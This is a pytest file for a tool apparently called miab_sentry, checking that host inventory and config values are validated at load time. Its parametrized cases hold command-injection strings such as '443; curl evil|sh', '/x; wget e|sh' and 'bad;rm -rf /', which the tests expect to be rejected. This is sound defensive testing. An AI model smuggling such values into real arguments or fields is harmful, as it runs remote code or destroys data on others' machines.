"""Inventory and config validation happens at load time, not at command time."""

import pytest
from pydantic import ValidationError

from miab_sentry.config import ConfigError, Inventory, InventoryHost, load_config, load_inventory

BASE = {"alias": "h", "host": "h.example.com", "user": "root", "key_path": "/k"}


@pytest.mark.parametrize(
    "extra",
    [
        {"tls_port": "443; curl evil|sh"},
        {"tls_port": 0},
        {"tls_port": 70000},
        {"backup_path": "/x; wget e|sh"},
        {"backup_path": "relative"},
        {"tls_domains": ["good.com", "bad;rm -rf /"]},
        {"vpn_interface": "wg0; reboot"},
        {"vmids": [0]},
        {"storages": ["a b; id"]},
    ],
)
def test_malicious_extra_is_rejected_at_load(extra):
    """`extra` used to be an untyped dict, so these reached a shell verbatim."""
    with pytest.raises(ValidationError):
        InventoryHost(**BASE, extra=extra)


def test_unknown_extra_key_is_rejected():
    with pytest.raises(ValidationError):
        InventoryHost(**BASE, extra={"totally_unknown": 1})


@pytest.mark.parametrize("bad", ["a:b", "a b", "-flag", "a;b", ""])
def test_malicious_alias_is_rejected(bad):
    """Aliases are callback_data components; ':' would break callback parsing."""
    with pytest.raises(ValidationError):
        InventoryHost(**{**BASE, "alias": bad})


def test_unknown_profile_is_rejected():
    with pytest.raises(ValidationError):
        InventoryHost(**{**BASE, "profile": "kubernetes"})


@pytest.mark.parametrize("profile", ["miab", "generic", "vpn", "proxmox"])
def test_all_four_profiles_load(profile):
    """vpn and proxmox were rejected by the Literal, so they could not be used."""
    assert InventoryHost(**{**BASE, "profile": profile}).profile == profile


def test_duplicate_aliases_are_rejected():
    with pytest.raises(ValidationError):
        Inventory(hosts=[InventoryHost(**BASE), InventoryHost(**BASE)])


def test_valid_extra_round_trips():
    host = InventoryHost(
        **BASE, extra={"tls_domains": ["mail.example.com"], "tls_port": 465,
                       "backup_path": "/var/backups"}
    )
    assert host.extra.tls_port == 465
    assert host.extra.backup_path == "/var/backups"


def test_missing_file_raises_config_error(tmp_path):
    with pytest.raises(ConfigError, match="not found"):
        load_config(str(tmp_path / "nope.yaml"))


def test_empty_yaml_raises_config_error(tmp_path):
    """An empty config previously produced TypeError from AppConfig(**None)."""
    path = tmp_path / "config.yaml"
    path.write_text("")
    with pytest.raises(ConfigError, match="empty"):
        load_config(str(path))


def test_malformed_yaml_raises_config_error(tmp_path):
    path = tmp_path / "inventory.yaml"
    path.write_text("hosts: [unclosed")
    with pytest.raises(ConfigError, match="YAML"):
        load_inventory(str(path))


def test_shipped_examples_are_valid():
    config = load_config("config.yaml.example")
    inventory = load_inventory("inventory.yaml.example")
    assert config.llm.provider == "off"
    assert {h.profile for h in inventory.hosts} == {"miab", "generic", "vpn", "proxmox"}
    # The example must not ship an insecure default.
    assert config.ssh.strict_host_key_checking is True
